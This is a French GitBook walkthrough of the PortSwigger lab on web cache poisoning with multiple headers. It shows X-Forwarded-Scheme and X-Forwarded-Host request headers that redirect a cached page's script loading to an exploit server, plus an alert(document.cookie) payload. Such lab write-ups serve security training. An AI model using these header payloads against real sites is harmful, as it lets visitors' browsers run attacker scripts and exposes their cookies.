---
icon: face-woozy
---

# Empoisonnement du cache avec plusieurs en-têtes

### Web cache poisoning with multiple headers

{% embed url="https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers" %}

Ce laboratoire présente une vulnérabilité d’empoisonnement du cache web exploitable uniquement en combinant plusieurs en-têtes HTTP.\
Un utilisateur visite la page d’accueil environ une fois par minute.\
L’objectif est d’empoisonner le cache afin que la réponse exécutée dans le navigateur de la victime déclenche `alert(document.cookie)`.

**Analyse initiale**

* Interception de la requête vers la racine du site (`/`).
* La réponse semble mise en cache et réutilisée pour les visiteurs suivants.

<figure><img src="../../.gitbook/assets/{0F64DF9A-07F8-4601-BC70-7AFE443A1B12}.png" alt=""><figcaption></figcaption></figure>

**Découverte des en-têtes exploitables**

* Utilisation de l’extension **Param Miner** pour deviner des en-têtes non indexés.

<figure><img src="../../.gitbook/assets/{A8EF8A34-8BF4-4542-AC47-69A01DF4B1DD}.png" alt=""><figcaption></figcaption></figure>

* L’outil détecte l’en-tête **`X-Forwarded-Scheme`**.

<figure><img src="../../.gitbook/assets/{7C3850DE-C0EE-4358-BB2E-E2E6E02221D7}.png" alt=""><figcaption></figcaption></figure>

**Test de `X-Forwarded-Scheme`**

* Cet en-tête indique si la requête est traitée comme provenant de HTTP ou HTTPS.
* En envoyant :

```http
X-Forwarded-Scheme: http
```

* Le site tente de se comporter comme s’il était servi en HTTP.

<figure><img src="../../.gitbook/assets/{F21A17E2-5562-4620-A0DB-2B037F9BFB91}.png" alt=""><figcaption></figcaption></figure>

Cela provoque un dysfonctionnement et les ressources ne se chargent plus correctement à cause de redirections incorrectes.

<figure><img src="../../.gitbook/assets/{FE596C33-DFDA-4177-A682-6F25A527807D}.png" alt=""><figcaption></figcaption></figure>

**Ajout d’un second en-tête : `X-Forwarded-Host`**

```http
X-Forwarded-Host: test.com
```

* Le site tente alors de charger ses ressources depuis ce domaine.

<figure><img src="../../.gitbook/assets/{C10DBE35-F253-4C64-BD92-F618F8A55176}.png" alt=""><figcaption></figcaption></figure>

On observe notamment le chargement du fichier JavaScript :

Ce script est exécuté automatiquement au chargement de la page.

<figure><img src="../../.gitbook/assets/{DBD08CC4-ACD7-484C-8FFD-4C16D9108FD6}.png" alt=""><figcaption></figcaption></figure>

**Exploitation avec l’Exploit Server**

* L’objectif est de forcer le chargement du fichier JavaScript depuis l’Exploit Server.

```http
X-Forwarded-Scheme: http
X-Forwarded-Host: exploit-0a3a002204e750ae80a9206c011700a8.exploit-server.net/exploit
```

Sur l’Exploit Server :

* Création d’un fichier accessible à l’URL :

Contenu du fichier :

```javascript
alert(document.cookie)
```

<figure><img src="../../.gitbook/assets/{AE1EF4E2-4894-4B50-ACB5-A5478E992741}.png" alt=""><figcaption></figcaption></figure>

**Résultat**

* La page d’accueil charge désormais le script JavaScript depuis l’Exploit Server.

<figure><img src="../../.gitbook/assets/{859D4763-5D46-4276-AC29-CCCAA35BC9A9}.png" alt=""><figcaption></figcaption></figure>

* La réponse empoisonnée est mise en cache.
* Lorsqu’un utilisateur visite la page, le script s’exécute automatiquement.
* Une alerte affichant `document.cookie` apparaît dans le navigateur de la victime.

<figure><img src="../../.gitbook/assets/{24DB66DC-4961-4D76-B44E-5B70F3D33113}.png" alt="" width="427"><figcaption></figcaption></figure>
